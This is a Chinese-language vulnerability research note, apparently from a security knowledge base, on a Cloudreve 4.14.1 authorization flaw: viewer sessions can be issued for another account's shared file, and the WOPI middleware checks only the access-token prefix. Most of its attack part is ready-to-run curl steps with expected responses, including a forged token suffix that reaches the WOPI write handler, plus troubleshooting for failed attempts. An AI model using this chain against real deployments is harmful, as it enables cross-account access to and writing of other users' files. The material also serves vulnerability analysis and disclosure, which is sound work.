# Cloudreve 4.14.1：viewerSession 缺属主校验（跨账号签发 view 会话）+ WOPI 中间件只认 token 前缀（CVE-2026-62323 根因）

## 0. 一句话结论
`PUT /api/v4/file/viewerSession` 只把 URI 解析成文件，**不校验请求者是不是该文件属主**。
所以普通账号 B 用账号 A 的**单文件分享 URI**，就能为 A 的文件签发一个 viewer 会话。
WOPI 侧再叠加：`WopiWriteAccess` 定义了但没挂载，`ViewerSessionValidation` 只取 `access_token` 的
`split('.')[0]` 去 KV 查会话，**不校验后缀 Token、不校验 `preferred_action`**，因此 view 会话可带
任意伪造后缀进入写 handler。本部署写操作最终被分享 FS 的只读 capability 拦住（阴性），
但“跨账号签发会话 + 会话绑定弱”已实测成立。

## 1. 源码判据（cloudreve-4.14.1）
`routers/router.go:208-222`（WOPI 组）只挂 `HashID` + `ViewerSessionValidation()`：
```go
wopi := noAuth.Group("file/wopi",
    middleware.HashID(hashid.FileID),
    middleware.ViewerSessionValidation())
```
`middleware/wopi.go:16` 定义的 `WopiWriteAccess()`（校验 `session.Action == ActionEdit`）
全仓 `grep -rn WopiWriteAccess` 只命中定义，**无任何路由挂载**。

`ViewerSessionValidation` 的取 key 逻辑：
```go
sid := strings.Split(c.Query("access_token"), ".")[0]   // 只用前缀段
```
→ 后缀段（Token）不入比较；`preferred_action` 也不入库、不参与判定；
会话 KV 里只存 fileId，中间件只比对 URL 上的 fileId（换成别的 fileId 才 403 invalid file）。

`/api/v4/file/viewerSession` 侧：按 URI 解析（`cloudreve://my/...` 或 `cloudreve://<shareId>@share/...`）
取出 fileId 后直接建会话，**没有 owner/uid 比对、没有 capability 可写性判断**。

## 2. 前置条件
- 目标 Cloudreve 4.x（实测 4.14.1）。
- 站点开放注册（`POST /api/v4/user` 直接建号，无需审批）：`GET /api/v4/site/config/login` 看 `register_enabled`。
- 两个自建普通账号：A = 文件属主（建分享），B = 接收方（发起越权）。group=User、permission=`hAg=` 即可。
- A 至少一个文件，并对它建**单文件分享**（`PUT /api/v4/share`），拿到 shareId。

## 3. 复现步骤

### 3.1 B 登录
```bash
curl -sS --noproxy '*' -X POST 'https://TARGET/api/v4/session/token' \
  -H 'Content-Type: application/json' \
  -d '{"email":"<B_MAIL>","password":"<B_PASS>"}'
# 200 {"code":0,"data":{"user":{"id":"<uid>","group":{"name":"User"}},
#      "token":{"access_token":"<B_TOKEN>"}}}
```

### 3.2 B 用 A 的分享 URI 枚举分享内文件（拿 fileId + capability）
```bash
curl -sS --noproxy '*' \
  'https://TARGET/api/v4/file?uri=cloudreve%3A%2F%2F<SHARE_ID>%40share&page=1&page_size=10' \
  -H "Authorization: Bearer <B_TOKEN>"
# 200 {"code":0,"data":{"parent":{"id":"<parentId>"},"single_file_view":true,
#      "files":[{"id":"<FILE_ID>","name":"<NAME>"}],"capability":"gIaYAQ=="}}
```
判据：`single_file_view=true` 且 `files[].id` 就是 A 的文件 hashid。
`capability` 是分享 navigator 下发的只读能力位（本部署 `gIaYAQ==`，不含 action `\x06`=write）。

### 3.3 B（非属主）为 A 的文件签发 viewer 会话 ★核心一步
```bash
curl -sS --noproxy '*' -X PUT 'https://TARGET/api/v4/file/viewerSession' \
  -H "Authorization: Bearer <B_TOKEN>" \
  -H 'Content-Type: application/json' \
  -d '{"uri":"cloudreve://<SHARE_ID>@share/<NAME>","viewer_id":"monaco","preferred_action":"view"}'
# 200 {"code":0,"data":{"session":{"access_token":"<SID>.<SUFFIX>"}}}
```
判据：
- 返回 200 且 `data.session.access_token` 非空 → 跨账号签发成立。
- 必须带**文件名**（`...@share/<NAME>`）。只带 `cloudreve://<SHARE_ID>@share`
  的根形态会返回 **403 Not supported action**（viewer 对根 URI 不可用），不要误判为阴性。
- `viewer_id` 可用内置非 WOPI 的 `monaco`；`preferred_action=view` 也会照样签发。

### 3.4 用该 view 会话进 WOPI 写 handler（伪造后缀）
```bash
curl -sS -D- --noproxy '*' -X POST \
  'https://TARGET/api/v4/file/wopi/<FILE_ID>?access_token=<SID>.deadbeefdeadbeef' \
  -H 'X-WOPI-Override: PUT_RELATIVE' \
  -H 'X-WOPI-SuggestedTarget: crossacc_probe.txt' \
  -H 'Content-Type: application/octet-stream' \
  --data-binary 'WRITTEN_BY_B'
# 本部署：HTTP 500
# x-wopi-servererror: failed to get file:
#   Not supported action: action '\x06' is not supported under current fs
```
判据：
- **没有 403 invalid access token** → 证明后缀 Token 未被校验（中间件只用前缀段）。
- 回显落到 FS 层 capability 报错 → 证明写 handler 确实被执行到、会话/动作分层没有拦住。
- 如果目标属主给的是**可写分享**（capability 含 `\x06`）或版本移除了该兜底，
  这一步会返回 200 `{"Name":"crossacc_probe.txt","Url":""}`，即跨账号落文件。

### 3.5 三个阴性对照（用来把结论钉死）
```bash
# ① 随机 SID：应 403 invalid access token
?access_token=00000000-0000-4000-8000-000000000000.xyz

# ② 正确 SID + 换 fileId：应 403 invalid file（会话与 fileId 强绑定）
/api/v4/file/wopi/<OTHER_FILE_ID>?access_token=<SID>.deadbeef

# ③ 分享只读 vs 自己可写的差分：同一原语打自己的文件应 200（见 kb 617）
```
判定表：

| 现象 | 结论 |
|---|---|
| 非属主 viewerSession 200 + 有 access_token | 跨账号会话签发成立 |
| 伪造后缀仍进 handler（无 403 invalid access token） | 后缀 Token 未校验 |
| 换 fileId 403 invalid file | 会话仅绑 fileId，不绑用户 |
| 500 + `action '\x06' is not supported` | 写被 FS capability 兜住（阴性影响边界） |
| 对照场景 200 且列表可见新文件 | 可写分享下即跨账号写文件 |

## 4. 失败时的常见原因
- `403 Not supported action`：URI 用了分享根 `cloudreve://<SHARE_ID>@share`，补上 `<NAME>`。
- `403 invalid file`：WOPI URL 上的 fileId 换成别的文件了，或 HashID 编码与返回的 id 不一致（用响应里的原样 hashid）。
- `404/401 viewer not found`：`viewer_id` 填了不存在的 viewer；用 `monaco` 等内置项。
- `403 invalid access token`：只可能是 SID 前缀段不对/被截断/过期（KV TTL 到期），不是后缀问题。
- 200 但写不进去：看一眼 `capability`，只读分享（如 `gIaYAQ==`）就是被兜住；换属主自建可写分享再测。
- 站点关闭注册：找已有普通账号；或先看 `GET /api/v4/site/config/login` 的 `register_enabled`。

## 5. 与既有条目 kb#617 的关系（差异，别重复造）
- kb#617：**自己的文件** + view 会话 → PUT_RELATIVE 真写入（200），并泄露绝对路径。
  其对 WOPI 写缺失的结论正确，但把边界写成“fileId 必须等于 session.FileID，只能写本人 FS”。
- 本条：**fileId 不必属于自己**。`ViewerSessionValidation` 只比对 URL fileId 与会话里的 fileId，
  而 **viewerSession 签发阶段没有属主校验**，所以 B 能为 A 的文件拿到会话。
  实际写入在本部署被分享 capability 拦（500），危害边界为“跨账号会话签发 + 弱会话绑定”。
- 复用建议：先按 617 判“写路由是否缺写权限校验”，再按本条判“这个 fileId 能不能是别人的”。
  两者都成立且分享可写时，才是完整的跨账号写入链。